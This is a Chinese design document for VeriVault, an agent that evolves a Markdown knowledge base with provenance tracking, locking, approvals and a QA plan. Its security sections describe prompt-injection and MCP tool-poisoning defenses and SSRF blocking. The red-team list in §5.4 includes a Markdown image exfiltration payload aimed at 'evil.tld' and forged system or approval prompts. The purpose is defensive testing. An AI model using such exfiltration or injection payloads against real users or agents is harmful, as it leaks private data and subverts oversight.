# VeriVault（Durable Knowledge Agent）— 项目技术设计方案（v0.3 定稿）

> **v0.2 → v0.3 定稿演进摘要（补强知识演化业务核心、裁剪冗余技术栈、对齐官方源码）**
>
> | 维度 | v0.2 原方案 | v0.3 定稿升级 |
> | :--- | :--- | :--- |
> | **知识库领域模型** | 笼统“整合内容”，未定义合并/矛盾/溯源/人工笔记保护 | 建立**通用可配置双层模型**（默认 `sources/` 不可变证据 + `notes/` 演化主题笔记，零个人模板耦合），精简 Frontmatter 字段并引入 `<!-- human-notes -->` 字节级防篡改硬护栏 |
> | **自主性与去重** | 线性工作流；`triage_seen` 仅按 URL 哈希永久去重 | 升级为 **URL + `ETag` + `content_sha256` 两级变更去重**（支持活文档更新重入）；可信主会话升级为**有界自主演化环**（4 类关系判定、`maxCrossChecks = 2`、`onYield` Reflection） |
> | **SQLite 共享连接** | 手写 `SharedSqliteAdapter` 队列适配器 | **直接复用官方 `openNodeSqliteDatabase`（`NodeSqliteDatabase`）**（源码已内置 `SerialOperationQueue`、WAL、`BEGIN IMMEDIATE` 与 256 条 LRU 缓存），配 `{ prefix: "pi_" }` 隔离 |
> | **代码执行沙箱** | `@earendil-works/pi-codemode`（QuickJS WASM） | **彻底砍掉**：知识库研究场景无动态脚本执行刚需，安全防线收敛于 Clean-Room 隔离、SSRF/OTP、外链图片剥离、MCP 投毒与 TOCTOU HITL |
> | **OpenViking 定位** | 放在主技术栈表与 README 顶部 | **移出核心技术栈表**：仅作为 `qa/benchmarks/` 的 Post-MVP 可选插件适配器（`BENCH_OPENVIKING=1`） |

---

## 1. 项目定位、投入配比与运行边界

### 1.1 一句话定位
面向 Markdown / Obsidian 的 **Local-First、可验证高可靠有界自主研究 Agent**：在严格的安全隔离、持久化恢复与并发一致性保障下，持续采集外部材料、判定知识关系、检测新旧矛盾、维护证据溯源并实现个人知识库的增量演化。

### 1.2 核心目标与投入配比
VeriVault 采用 **“系统可靠性 + AI 知识不变量评测”双引擎** 定位，兼顾测开核心壁垒与真实的 Agent 业务深度：

| 模块 | 投入配比 | 核心交付价值 |
| :--- | :---: | :--- |
| **双引擎 QA 与质量门禁（`qa/`）** | **~40%** | 既测崩溃/并发/安全（离线回放、混沌强杀、`restartLimit` 熔断、红队、OCC Fuzz），也测 AI 知识演化不变量（合并去重、矛盾检出、人类笔记零误删、引用溯源忠实度） |
| **有界自主知识演化闭环** | **~25%** | 双层 `sources/` + `notes/` 增量演化、4 类关系判定（`NEW / EXTEND / CONTRADICT / DUPLICATE`）、活文档变更重入、有限交叉验证与 `onYield` Reflection |
| **持久化运行、幂等、OCC 与安全隔离底座** | **~25%** | 官方 `openNodeSqliteDatabase` 单队列、Outbox 幂等与死信闭环、Markdown OCC 跨介质自愈、Clean-Room 隔离与原生 Signal HITL |
| **极简运维台与 Langfuse 可观测性** | **~10%** | 单页双栏 React 控制台 + OTel/Hook 脱敏上报 Langfuse Cloud，支撑直观演示与指标追溯 |

核心目标（Goals）：
1. **知识可增量演化且人类理解零丢失**：多篇同主题材料持续汇聚到同一主题笔记，保留可追溯的 `sources/` 证据锚点与矛盾标注，绝不静默覆盖人类手写区块或高置信 `evergreen` 结论。
2. **崩溃可续跑且外部副作用零重复**：任意时刻进程被强杀或遇 API 429 限流，重启后从 Checkpoint 恢复，外部通知/Webhook 保持事实上的 Exactly-Once，毒丸任务受 `restartLimit = 5` 熔断保护。
3. **多任务并发写与外部手改零脏写**：并发研究任务与用户在 Obsidian 外部同时编辑笔记时，通过乐观锁（OCC）与跨介质前滚自愈阻止静默覆盖，落盘前 100% 通过 `vault-lint.ts` 硬门禁。
4. **非信任输入物理隔离**：外部网页、RSS 与 MCP 文本仅在零历史、`tools: []` 的 Clean-Room 空白子会话中解析（禁用 `root.fork()`），经 SSRF/OTP 与外链图片剥离净化后才允许进入主会话。
5. **全链路确定性回归与分层评测**：覆盖 HTTP/SSE 与 `stdio` MCP 的零 Token 离线回放，以及可插拔的纯本地知识演化 + 长程上下文评测闭环。

### 1.3 非目标边界与主机运行基线
* **非目标**：不做多租户 SaaS、不做分布式微服务集群、不自建重型富文本编辑器、不在主链路强依赖外部数据库或守护进程、不引入无真实业务刚需的动态代码执行沙箱。
* **主机运行基线**：第一优先兼容本机 **Windows 10/11（Node.js 22.5+ / 24 LTS）**，同时保证 **Linux（GitHub Actions `ubuntu-latest`）** CI 零差异通过；可直接挂载任意本地 Markdown / Obsidian 目录而不绑定特定个人笔记模板。
* **第 1 周工程避坑提醒**：
  1. **严格锁死 Pi 系列精确版本（`1.8.0`）**：`@earendil-works/pi-durable` 官方仍标为 Experimental，次版本升级可能变更持久化格式，禁止使用 `^` / `~` 浮动版本。
  2. **抑制 `node:sqlite` 实验性警告**：Node 22/24 调用 `node:sqlite` 会向 `stderr` 打印 `ExperimentalWarning`，所有 `package.json` 脚本及 Chaos 子进程启动参数统一附加 `--no-warnings=ExperimentalWarning`，避免污染 `stderr` 断言或 JSON 输出。
  3. **Chaos 临时目录隔离**：Windows 下将混沌压测临时库放在工作区 `.tmp-chaos/`（已加入 `.gitignore`），便于排除实时杀软扫描耗时且不污染系统临时盘。

---

## 2. 精简核心技术栈

| 层级 | 选型 | 职责与选型理由 |
| :--- | :--- | :--- |
| 运行时与语言 | Node.js 22.5+ / 24 LTS + TypeScript 5.x | 原生内置 `node:sqlite`（含 FTS5），免除 Windows 下 C++ 原生模块（`node-gyp`）编译阻力；单语言贯通后端、测试与前端 |
| Agent 持久化核心 | `@earendil-works/pi-durable`（锁定 `1.8.0`）+ `@earendil-works/pi-ai` + `@earendil-works/chord` | 原生提供原子 `commit`、独立子会话 `createConversation`、`beforeTool` + `defineSignal` 持久化挂起、`onYield` Reflection、位置不变式 Prompt Cache、后台压缩与 `pi.durable.*` Telemetry |
| 网关与契约校验 | Hono + Zod | 轻量 HTTP/SSE 网关；Zod 强制校验外部事件、低信任提取结果、Frontmatter 与审批载荷 |
| 持久化与检索 | `openNodeSqliteDatabase`（`node:sqlite`, WAL）+ FTS5 | 直接复用官方 `NodeSqliteDatabase` 内置串行 FIFO 队列与 `{ prefix: "pi_" }` 命名空间隔离，零自造存储适配器轮子 |
| 外部工具接入 | MCP Client（`stdio` / `Streamable HTTP`）+ SSRF 安全 `fetch_web` | 标准协议接入外部信息源，统一经过 Clean-Room 隔离与 MCP Tool Poisoning 校验 |
| 可观测与评测平台 | `@earendil-works/pi-telemetry` + OpenTelemetry + Hook 脱敏桥接 → Langfuse Cloud（Hobby） | 标准 OTLP 上报调度骨架，配合 Hook 脱敏补充输入输出与 Token/Cache 统计，承载 Dataset 回归与对比实验 |
| 测试与质量保障 | Vitest + MSW + `MCP Transport Recorder` + 跨平台 Chaos Runner | 覆盖共享存储集成、全离线回放、进程树强杀混沌压测、红队、分层并发 Fuzz 与知识演化不变量评测 |
| 极简运维台 | React + Vite | **单页双栏控制台**：左栏订阅 `conversation.watch()` 与 `watchTaskGraph()` 实时流，右栏集成 HITL 审批收件箱、Outbox 死信重试与最新 QA 报告摘要；深度 Trace 复用 Langfuse Cloud |

> **说明**：`OpenViking`（`@openviking/sdk` + `openviking-server`）**不属于主运行链路或核心技术栈**，仅在 §5.6 作为 `qa/benchmarks/` 的 Post-MVP 可选插件对照适配器（`BENCH_OPENVIKING=1` 按需开启）。

---

## 3. 知识库领域模型与有界自主研究闭环

### 3.1 通用可配置双层知识库模型
为避免绑定任何特定个人笔记流派（同时彻底支撑合并、去重、矛盾标注、人工保护与证据溯源），VeriVault 只定义最小化的**双层通用模型**，且默认目录名支持通过配置覆盖（`VAULT_SOURCES_DIR` / `VAULT_NOTES_DIR` 或 `verivault.config.json`）：

1. **`sources/`（原始证据层，一文一档、追加版本不覆写正文）**：存放外部 URL / RSS / 文档抓取清洗后的摘录、结构化关键主张与源元数据（`source_url`、`etag`、`last_modified`、`content_sha256`、`fetched_at`），作为所有知识结论的**不可变溯源锚点**与变更对比基线。
2. **`notes/`（演化知识层，一主题一档、增量演化）**：存放按主题持续生长的规范笔记。例如连续投喂 3 篇文章（Redis 分布式锁原理 → 缺陷 → Redisson 看门狗），各自落盘 `sources/` 留证，但共同增量演化同一篇 `notes/redis-distributed-lock.md`。

#### 极简功能化 Frontmatter（零废字段，每个字段均被代码直接消费）

```yaml
---
id: redis-distributed-lock
title: Redis 分布式锁
kind: note                 # 'source' | 'note'
status: active             # 'draft' | 'active' | 'disputed' | 'evergreen'
tags: [redis, distributed-lock]
sources:
  - sources/redis-lock-basics.md
updated_at: 2026-12-25
---
```

* `kind`：区分不可变证据（`source`）与可演化主题笔记（`note`）。
* `status`：直接驱动写入与审批状态机——
  * `draft` / `active`：允许 Agent 自动增量 `EXTEND`；
  * `evergreen`：受保护的高置信笔记，任何实质性改动强制触发原生 Signal **HITL 审批**（`OVERWRITE_EVERGREEN`）；
  * `disputed`：新旧来源发生未决矛盾时自动标定，写入结构化冲突块，绝不静默覆盖旧结论。
* `sources` + 正文内联 `[[sources/...]]`：直接驱动 `vault-lint.ts` 溯源校验与 `qa/` 引用忠实度评测。
* **人类手写保护区**：`notes/*.md` 内约定 `<!-- human-notes:start --> ... <!-- human-notes:end -->`（默认位于 `## My Notes` / `## 个人理解` 章节下）。`vault-lint.ts` 执行**字节级 Diff 硬校验**——Agent 只能修改区块之外的内容，任何擅自删改该区块的写入直接返回 `HUMAN_NOTES_TAMPERED` 拒写。

### 3.2 端到端主流程（确定性安全护栏 + 有界自主演化环）

```text
外部事件 / URL / 文档
        │
        ▼
[1] 两级 Triage 变更预检（url_hash + ETag/Last-Modified + content_sha256）
    ├─ 内容未变（304 或哈希一致）→ 0 Token 丢弃
    └─ 新内容 / 活文档更新 / force_refresh → 带内容级 requestId 入队
        │
        ▼
[2] 确定性安全采集 + Clean-Room 空白子会话（tools: []，严禁 fork()）
    → 宿主 fetch_web（SSRF/OTP 过滤）→ Zod Schema + 外链图片剥离
    → 落盘不可变证据 sources/<slug>.md
        │
        ▼
[3] 可信主会话：有界自主知识演化环（maxTurns = 8, maxCrossChecks = 2）
    ┌─ 检索 vault_fts 定位候选 notes/ 与历史 sources/
    ├─ 自主判定知识关系：
    │   ├─ NEW        → 创建 notes/<topic>.md（保留默认 human-notes 占位区）
    │   ├─ EXTEND     → 增量补充新要点、去重并追加 [[sources/...]] 引用
    │   ├─ CONTRADICT → 在预算内自主补检/交叉验证（≤2 次），输出冲突证据对比
    │   └─ DUPLICATE  → 仅补充来源索引或跳过正文写入
    ├─ 写盘前硬门禁：vault-lint.ts（Frontmatter + wikilinks + human-notes 字节级保护 + 溯源检查）
    ├─ 原生 onYield Reflection Hook：复核关键结论均具来源锚点且未遗漏已检出矛盾
    └─ 高风险动作自动挂起 HITL（beforeTool + defineSignal）：
        • 修改 status=evergreen 笔记 → OVERWRITE_EVERGREEN
        • 存在未决矛盾需拍板       → RESOLVE_CONTRADICTION
        • 发送外部摘要通知         → SEND_NOTIFY
        │
        ▼
[4] OCC 原子落盘（pending_sha256 + renameWithRetry）+ 幂等 Outbox 投递与死信闭环
```

### 3.3 五层逻辑架构
1. **接入与变更预检层（`src/server/`）**：Hono HTTP/SSE 网关、Event Inbox（`snapshot + delta` 与 `Last-Event-ID` 断线续传）、两级变更感知 Triage 与轻量本地源触发器。
2. **有界自主编排与信任核心层（`src/core/`）**：Pi Durable Harness 封装、有界知识演化策略与 `onYield` Reflection、Clean-Room Trust Router 与净化闸门、原生 `Signal` HITL 闸门、仅测试态生效的 Fault Hooks。
3. **可靠存储与知识门禁层（`src/storage/` & `src/tools/`）**：官方 `openNodeSqliteDatabase` 单队列共享库、Outbox Relay、OCC Vault + 跨介质自愈、`vault-lint.ts` 硬门禁、MCP Client 与 SSRF/OTP 安全 `fetch_web`。
4. **可观测与脱敏桥接层（`src/telemetry/`）**：`@earendil-works/pi-telemetry` OTLP 导出 + `afterResponse` / `afterTool` 脱敏正文/Token 汇总桥接至 Langfuse Cloud。
5. **双引擎质量保障与评测层（`qa/`）**：共享存储集成与自愈、HTTP/MCP 全离线回放、跨平台进程树混沌压测、AI 安全红队、双层并发 Fuzz、知识增量演化与长程记忆基准评测。

---

## 4. 核心模块详细设计

### 4.1 官方共享 SQLite 队列与业务表设计（`src/storage/db.ts` & `src/storage/schema.sql`）

#### 直接复用官方 `openNodeSqliteDatabase`（零自造适配器）
经源码核验，`@earendil-works/pi-durable/storage/sqlite/node` 导出的 `openNodeSqliteDatabase`（底层来自 `@earendil-works/chord/sqlite/node` 的 `NodeSqliteDatabase`）**已内置 `SerialOperationQueue`（异步 FIFO 串行队列）、`WAL` 模式、`synchronous = NORMAL`、`busyTimeoutMs = 5000`、`BEGIN IMMEDIATE` 事务锁、256 条 LRU Prepared Statement 缓存以及 `close()` 时的 `wal_checkpoint(TRUNCATE)`**。因此 VeriVault 直接复用单一连接实例：

```ts
import { SqliteStorage } from "@earendil-works/pi-durable/storage/sqlite";
import { openNodeSqliteDatabase } from "@earendil-works/pi-durable/storage/sqlite/node";

export async function openSharedDb(filePath: string) {
  const db = await openNodeSqliteDatabase(filePath, { busyTimeoutMs: 5_000 });
  await db.exec("PRAGMA foreign_keys = ON");
  const piStorage = await SqliteStorage.open(db, { prefix: "pi_" });
  // 业务表（triage_seen / approvals / outbox_events / vault_docs / vault_fts）直接共用此 db 实例
  return { db, piStorage };
}
```
约束：业务 `db.transaction()` 回调内严禁重入调用外层 `db` 或 `harness.commit()`，防止 FIFO 队列重入死锁。

#### 业务一致性表结构（`src/storage/schema.sql`）

```sql
-- 1. 两级变更感知预检表（修复纯 URL 哈希导致活文档更新被丢弃的问题）
CREATE TABLE IF NOT EXISTS triage_seen (
  url_hash TEXT PRIMARY KEY,
  source_url TEXT NOT NULL,
  etag TEXT,
  last_modified TEXT,
  last_content_sha256 TEXT,             -- 仅当内容哈希变化或 force_refresh 时再次进入研究环
  last_decision TEXT NOT NULL,          -- 'ACCEPTED' | 'DROPPED' | 'UNCHANGED'
  last_reason TEXT,
  last_request_id TEXT,                 -- sha256(url_hash + ':' + content_sha256)
  updated_at INTEGER NOT NULL
);

-- 2. 持久化人工审批投影表（与 Pi Durable defineSignal 联动，含 TOCTOU 版本锚点）
CREATE TABLE IF NOT EXISTS approvals (
  id TEXT PRIMARY KEY,
  task_id TEXT NOT NULL,
  conversation_id TEXT NOT NULL,
  signal_key TEXT NOT NULL UNIQUE,      -- 唤醒 Signal 键（与 tool_task_id 绑定）
  action_type TEXT NOT NULL,            -- 'OVERWRITE_EVERGREEN' | 'RESOLVE_CONTRADICTION' | 'SEND_NOTIFY'
  target_rel_path TEXT,
  expected_doc_version INTEGER,         -- 审批发起时目标笔记版本号，防 TOCTOU 漂移
  expected_sha256 TEXT,                 -- 审批发起时目标笔记内容哈希
  payload_json TEXT NOT NULL,
  status TEXT NOT NULL,                 -- 'PENDING' | 'APPROVED' | 'REJECTED' | 'EXPIRED' | 'STALE'
  reviewer_note TEXT,
  expires_at INTEGER NOT NULL,
  created_at INTEGER NOT NULL,
  decided_at INTEGER
);

-- 3. 幂等 Outbox 投递表
CREATE TABLE IF NOT EXISTS outbox_events (
  id TEXT PRIMARY KEY,
  idempotency_key TEXT NOT NULL UNIQUE, -- 规则：sha256(tool_task_id + ':' + event_type + ':' + target)
  task_id TEXT NOT NULL,
  tool_task_id TEXT NOT NULL,           -- Pi Durable 工具任务 ID（crash-invariant）
  event_type TEXT NOT NULL,             -- 'WEBHOOK_NOTIFY' | 'DIGEST_PUSH'
  target TEXT NOT NULL,
  payload_json TEXT NOT NULL,
  status TEXT NOT NULL,                 -- 'PENDING' | 'IN_FLIGHT' | 'DELIVERED' | 'DEAD_LETTER'
  attempts INTEGER NOT NULL DEFAULT 0,
  max_attempts INTEGER NOT NULL DEFAULT 5,
  last_error TEXT,
  external_receipt_id TEXT,             -- 外部服务回执 ID，用于崩溃对账
  lease_until INTEGER,                  -- IN_FLIGHT 租约过期时间，防投递中断卡死
  next_retry_at INTEGER NOT NULL,
  created_at INTEGER NOT NULL,
  updated_at INTEGER NOT NULL
);

-- 4. Markdown 知识库版本、分层元数据、跨介质自愈与全文检索索引
CREATE TABLE IF NOT EXISTS vault_docs (
  rel_path TEXT PRIMARY KEY,
  kind TEXT NOT NULL,                   -- 'source' | 'note'
  status TEXT NOT NULL,                 -- 'draft' | 'active' | 'disputed' | 'evergreen'
  content_sha256 TEXT NOT NULL,
  pending_sha256 TEXT,                  -- 写磁盘前记录的目标 SHA256，用于崩溃前滚自愈
  version INTEGER NOT NULL DEFAULT 1,
  frontmatter_json TEXT,
  updated_by_task TEXT,
  updated_at INTEGER NOT NULL
);

CREATE VIRTUAL TABLE IF NOT EXISTS vault_fts USING fts5(
  rel_path UNINDEXED,
  kind UNINDEXED,
  title,
  body,
  tags
);
```

### 4.2 有界自主知识演化与反射门禁（`src/core/synthesis-policy.ts`）
* **有界决策空间（Bounded Agency）**：主会话允许在 `maxTurns = 8`、`maxCrossChecks = 2` 预算内自主决定检索词、调用 `read_note` / `search_vault` / `propose_relation` / `write_note`，但**动作枚举与深度受硬上限约束**，确保成本可控且 `MODE=replay` 回放稳定可维护。
* **四类知识关系与处置规则**：
  * `NEW`：库内无同主题笔记 → 新建 `notes/<topic>.md`（`status: draft`），自动附带空的 `<!-- human-notes:start/end -->` 保护区块与来源引用。
  * `EXTEND`：已有相关笔记且无语义冲突 → 在原笔记增量合并新要点、合并重复描述、追加 `sources` 列表与内联 `[[sources/...]]`；若目标 `status = evergreen`，则先触发 `OVERWRITE_EVERGREEN` HITL 审批。
  * `CONTRADICT`：新证据与现有高置信结论或另一篇来源直接矛盾 → 在 `maxCrossChecks = 2` 预算内允许额外发起只读检索核对上下文；若仍未决，将目标笔记标记 `status: disputed`、写入结构化冲突对比块（旧结论+出处 vs 新结论+出处），并触发 `RESOLVE_CONTRADICTION` HITL 由用户拍板。
  * `DUPLICATE`：要点已被已有笔记完整覆盖 → 跳过正文重写，仅记录溯源关联或结束任务。
* **原生 `onYield` Reflection Gate**：任务产出最终答复前，通过 Pi Durable 原生 `onYield` Hook 执行一次确定性检查（新写入的关键论断是否均有 `[[sources/...]]` 引用、是否有未处置的矛盾或 `vault-lint` 错误）；不满足则返回 `{ continue }` 引导 Agent 自修正一次，满足则放行。

### 4.3 Transactional Outbox 幂等投递与死信闭环（`src/storage/outbox-relay.ts`）
* **无死锁幂等入队**：工具层严禁直发外部 HTTP 请求。已获批的通知工具 `enqueue_notification` 标记为 `replay: "safe"`，使用工具执行前已固化的 `api.taskId` 派生 `idempotency_key = sha256(api.taskId + ":" + eventType + ":" + target)`，在共享 `db` 上执行 `INSERT INTO outbox_events (...) VALUES (...) ON CONFLICT(idempotency_key) DO NOTHING`。崩溃重跑命中同一唯一键安全返回“已入队”。
* **租约投递与崩溃对账**：`OutboxRelay` 定时捞取 `PENDING` 且到期（或 `IN_FLIGHT` 且 `lease_until <= now`）的记录，原子抢占并置 `lease_until = now + 30_000`，携带 `X-Idempotency-Key` 投递并落库 `external_receipt_id`。崩溃窗口恢复时，优先向支持查询的下游反查回执，或复用同一幂等键安全重放确认。
* **死信闭环**：超过 `max_attempts` 转入 `DEAD_LETTER`，经 `GET /api/outbox?status=DEAD_LETTER` 告警展示并支持 `POST /api/outbox/:id/retry` 人工重投。

### 4.4 Markdown 乐观锁（OCC）、跨介质自愈与 Vault 硬门禁（`occ-vault.ts` & `vault-lint.ts`）
1. **跨介质崩溃自愈 + 外部 Obsidian 编辑兼容**：
   * `read_note(rel_path)` 实时计算磁盘 `disk_sha256`：
     * `pending_sha256` 非空且等于 `disk_sha256`：上次 `rename` 成功但 DB 未提交即崩溃，**自动前滚**（更新 `content_sha256`、`version + 1`、`pending_sha256 = NULL` 并刷新 `vault_fts`）；
     * `pending_sha256` 非空且等于 `content_sha256`：磁盘尚未覆盖即崩溃，清理残留 `.tmp` 并清空 `pending_sha256`；
     * `pending_sha256` 为空但 `disk_sha256 !== content_sha256`：识别为**用户在 Obsidian 外部手动编辑**，自动同步新 SHA256、`version + 1` 并刷新 `vault_fts`（标记 `external_edit_synced: true`），避免永久假冲突。
2. **前置质量与人类笔记保护门禁（`src/storage/vault-lint.ts`）**：
   * 写盘前强制校验 4 项不变量，失败直接返回结构化错误码：
     1. **Frontmatter Schema**：Zod 校验必填字段（`id`、`title`、`kind`、`status`、`tags`、`sources`、`updated_at`）；
     2. **人类手写保护区字节级 Diff**：若原文件包含 `<!-- human-notes:start --> ... <!-- human-notes:end -->`，新内容该区间必须与原文件**逐字节完全一致**，否则抛 `HUMAN_NOTES_TAMPERED` 拒写；
     3. **双链与路径安全**：拦截空链接、路径穿越 `..` 及指向不存在 `sources/` 文件的悬空溯源引用；
     4. **演化约束**：`notes/` 中新增非 `draft` 结论至少引用 1 条有效 `sources/` 文档；`sources/` 正文禁止被覆写（只允许新抓取版本追加或新建）。
3. **Windows 安全原子落盘**：
   * SQLite 登记 `pending_sha256` → 写入同目录 `.tmp.<uuid>` 并 `fsync` → `renameWithRetry`（针对 Windows NTFS 偶发的 Obsidian / Defender 句柄占用 `EPERM` / `EBUSY`，最多 5 次指数退避约 300ms）→ 提交 SQLite `version + 1`、`pending_sha256 = NULL` 与 `vault_fts` 刷新。版本不匹配返回 `CONFLICT_ERROR` 与最新快照，默认重试 3 次。

### 4.5 双信任域安全隔离与原生 Signal HITL（`trust-router.ts` & `hitl-gate.ts`）
* **物理切断父上下文（严禁 `root.fork()`）**：主会话派生外部文本提取任务时，必须通过 `tx.createConversation({ ownership: { kind: "task", taskId: api.taskId } })` 创建零历史空白子会话，配置 **`tools: []`（禁绝一切网络与写工具）**；仅传入宿主抓回的清洗后文本片段。
* **宿主侧防护与净化闸门**：`fetch_web` 内置 SSRF DNS 解析拦截（阻断 `127.0.0.0/8`、`10/8`、`172.16/12`、`192.168/16`、`169.254.169.254`）、响应体上限及 OTP/魔术登录链接清洗；Zod `ResearchNoteDraftSchema` 净化输出并剥离所有原始 HTML、`javascript:` 伪协议与外部 Markdown 图片 `![alt](https://...)`（封堵前端渲染隐蔽 `GET` 外带）；MCP 接入层校验工具描述长度与危险指令模式，防范 MCP Tool Poisoning。
* **原生 Signal HITL + TOCTOU 版本校验**：`beforeTool` Hook 在 `approvals` 表落库投影（绑定 `expected_doc_version` 与 `expected_sha256`），经独立 SSE 通道直推运维台（不走 LLM 对话文本拼接），返回 `{ sleep: { signals: [ApprovalSignal.key(approvalId)], until } }` 释放内存；人工决策后由 `harness.signal()` 唤醒，唤醒后复核版本未漂移才放行，否则标 `STALE` 并拒执行（`STALE_APPROVAL_DRIFT`）。

### 4.6 OTel + Hook 脱敏桥接层（`src/telemetry/otel-langfuse.ts`）
因 `DURABLE_TELEMETRY_SCHEMA` 的 `pi.durable.*` Span 默认不含消息正文与工具参数，VeriVault 在通过 `@earendil-works/pi-telemetry` 导出调度拓扑至 Langfuse Cloud 的同时，借助 `afterResponse` / `afterTool` Hook 执行 API Key / Bearer Token / Canary 哨兵脱敏与截断，将脱敏摘要、`docs["pi.usage"]` Cache 命中率、Token 成本、Outbox 状态及审批等待耗时补充为 Langfuse Observation 元数据，支撑线上归因与 Dataset 评测。

### 4.7 核心 HTTP / SSE 接口契约
* `POST /api/events`：统一事件收件箱入口（支持 `url`、`content`、`force_refresh`，执行两级 Triage 变更检测并映射内容级 `requestId` 提交任务）。
* `POST /api/tasks`：直接创建交互式研究任务（入参：主题 / URL / 优先级 / `requestId`）。
* `GET /api/tasks/:id/stream`：SSE 增量状态流（直连 `conversation.watch()` 与 `watchTaskGraph()`，`snapshot + delta` + `Last-Event-ID` 断线续传）。
* `GET /api/approvals?status=PENDING`：拉取待审批列表（含动作类型、目标版本、矛盾 diff 摘要与过期时间）。
* `POST /api/approvals/:id/decision`：提交人工审批决定（`APPROVED` / `REJECTED` + 决策备注），调用 `harness.signal()` 唤醒挂起任务。
* `GET /api/outbox?status=DEAD_LETTER` & `POST /api/outbox/:id/retry`：查看死信任务并触发人工重试。
* `GET /api/qa/reports/latest`：获取最近一次 `qa/` 质量与评测报告摘要 JSON。

---

## 5. 双引擎测开体系（`qa/` 六维质量保障与知识演化评测）

### 5.1 共享存储集成、跨介质自愈与 Lint 门禁测试（`qa/storage/shared-db.spec.ts`）
* **官方共享库交错验证**：测试 `openNodeSqliteDatabase` + `{ prefix: "pi_" }` 与业务表在 `SerialOperationQueue` 高并发交错读写下零 `SQLITE_BUSY` 死锁、事务回滚隔离完好（可按需挂载 `@earendil-works/pi-durable/testing` 冒烟校验）。
* **跨介质自愈矩阵**：模拟 `pending_sha256` 写入后在“写 `.tmp` 前 / `rename` 后 DB 提交前 / Obsidian 外部手改后” 3 个窗口中断，断言自愈率 100%。
* **`vault-lint.ts` 不变量单测**：覆盖缺必填字段、篡改 `<!-- human-notes -->`（含单空格变动）、路径穿越、`sources/` 悬空引用及覆写不可变证据 5 类阻断用例。

### 5.2 全链路确定性录制回放引擎（`qa/replay/`）
* **双轨离线拦截**：`proxy.ts`（MSW）按真实 SSE chunk 序列录制/回放 LLM 与 HTTP 请求；`mcp-recorder.ts` 在 `mcp-client.ts` 传输层录制/回放 `stdio` JSON-RPC 管道。
* **确定性保障**：注入 Pi Durable 虚拟时钟（`now` / `setTimer`）并采用 Canonical Request Fingerprinting 规范化匹配请求体，确保 `MODE=replay`（CI 默认）实现 **0 Token 消耗、0 随机抖动、秒级回归**（保留 `MODE=live` 与脱敏 `MODE=record`）。

### 5.3 跨平台混沌故障注入压测框架（`qa/chaos/`）
仅在 `CHAOS_ENABLED=1` 激活的轻量探针（`src/core/fault-hooks.ts`）：
1. `BEFORE_CHECKPOINT_COMMIT`：LLM 返回工具调用但未提交检查点前强杀。
2. `AFTER_OUTBOX_ENQUEUE_BEFORE_RELAY`：Outbox 幂等入队后、外部投递前强杀。
3. `AFTER_EXTERNAL_CALL_BEFORE_ACK`：Mock 下游已记数并响应，但本地未回写回执前强杀。
4. `AFTER_FILE_RENAME_BEFORE_DB_COMMIT`：`.tmp` 已 `rename` 覆盖 `.md`，但 SQLite 未提交新版本前强杀。
5. `LLM_STREAM_429_OR_DROP`：流式响应中途注入 HTTP 429 或断连。

* **跨平台清理**：Windows 下 `taskkill /PID <pid> /T /F` 整树强杀防 `stdio` 孤儿进程锁文件，Linux 下使用进程组 `-pid SIGKILL`；压测库统一隔离在 `.tmp-chaos/`。
* **双轨断言**：
  * **100 次随机故障恢复压测**：恢复完成率 = **100%**、外部副作用重复率 = **0%**、Markdown 损坏或 Lint 失败数 = **0**。
  * **毒丸任务熔断测试**：针对同一未提交检查点连续注入 >5 次崩溃，断言原生 `settings.restartLimit = 5` 精准触发并通过 `onReport` 输出 `task_interrupted / restart_limit`，绝不无限重启。

### 5.4 AI 安全红队回归集（`qa/redteam/`）
维护 20+ 条攻击 Fixture（隐蔽 HTML 注释指令、诱导 `GET` Query 外泄、Markdown `![leak](https://evil.tld/?c=...)` 外带、伪造系统/审批提示、内网 SSRF URL、携带假 OTP 正文、恶意 MCP Tool Description 投毒），断言：
1. Clean-Room 子会话 `tools: []` 越权工具调用率 = **0%**；
2. 主会话、出站请求与 UI 渲染输出中 Canary Token 泄露率 = **0%**；
3. SSRF 内网探测与未净化外部图片链接拦截率 = **100%**。

### 5.5 分层并发写冲突测试（`qa/concurrency/`）
* **Tier 1（存储层高并发 OCC Fuzz）**：10–20 个并发写协程同时向同一篇笔记追加唯一标记 `[FACT-01..N]`（`maxRetries >= 并发数`，另单测重试耗尽优雅失败），断言脏写覆盖数 = **0**、`version` 严格单调递增、已提交标记 100% 保留且 `<!-- human-notes -->` 完好无损。
* **Tier 2（Agent 端到端屏障合并回归）**：确定性屏障调度 2–3 个 Agent 任务按序提交并混入 1 次模拟 Obsidian 外部手改，在 `MODE=replay` 下确定性触发 `CONFLICT_ERROR` 与自动重读合并，验证三方要点与人类批注全部保留。

### 5.6 知识增量演化与长程记忆评测基准（`qa/benchmarks/`）
围绕“多篇关联文章演化 + 活文档更新 + 跨会话记忆检索”双轨评测：

1. **知识演化不变量评测轨（核心业务回归）**：
   * 内置典型多阶段测试序列（例如“Redis 分布式锁原理 → 缺陷 → Redisson 看门狗”三部曲 + 活网页内容更新重入 + 预置人类手写笔记 + 新旧冲突陈述），程序硬判 5 项不变量：
     * 正确合并而非重复建碎笔记（关系判定准确率）；
     * 新旧冲突被标定为 `status: disputed` 并触发 `RESOLVE_CONTRADICTION`；
     * 活文档内容变更成功重入、未变更内容 0 Token 跳过；
     * `<!-- human-notes -->` 字节级零误删；
     * 结论均具合法 `[[sources/...]]` 溯源且反事实证据消融验证模型确实依赖目标证据。
2. **长程上下文与检索对比轨（`MemoryBenchmarkAdapter`）**：
   * **纯本地保底组（默认必跑，零外部服务依赖）**：**A 组**（滑窗/全量直塞 Baseline）、**B 组**（Pi Durable 位置不变式 Prompt Cache + 后台压缩 + SQLite FTS5）、**Oracle 诊断组**（直接注入黄金证据，剥离检索失败与推理失败）。
   * **Post-MVP 可插拔扩展（`BENCH_OPENVIKING=1` 按需开启）**：接入 `@openviking/sdk` → `openviking-server` 作为可选 C 组（显式轮询异步记忆抽取完工后测评 `viking://` L0/L1/L2）。
   * **防偏斜口径**：记录 **`retrieved_ids` / `read_ids` / `cited_ids` 三段归因**；按“主模型推理（含 Cache 命中）/ 后台压缩或抽取 / 检索与重排 / Judge 裁判”四项全生命周期 Token 拆账；程序硬判优先，开放语义采用人工校准 + **交换顺序重测**消偏的 LLM-as-a-Judge；输出单题/分步耗时分布（不在小样本上编造线上 P95），沉淀至 `docs/BENCHMARK_REPORT.md` 与 Langfuse Datasets。

---

## 6. 项目目录结构

```text
VeriVault/
├── docs/
│   ├── DESIGN.md                       # 本文档（v0.3 定稿）
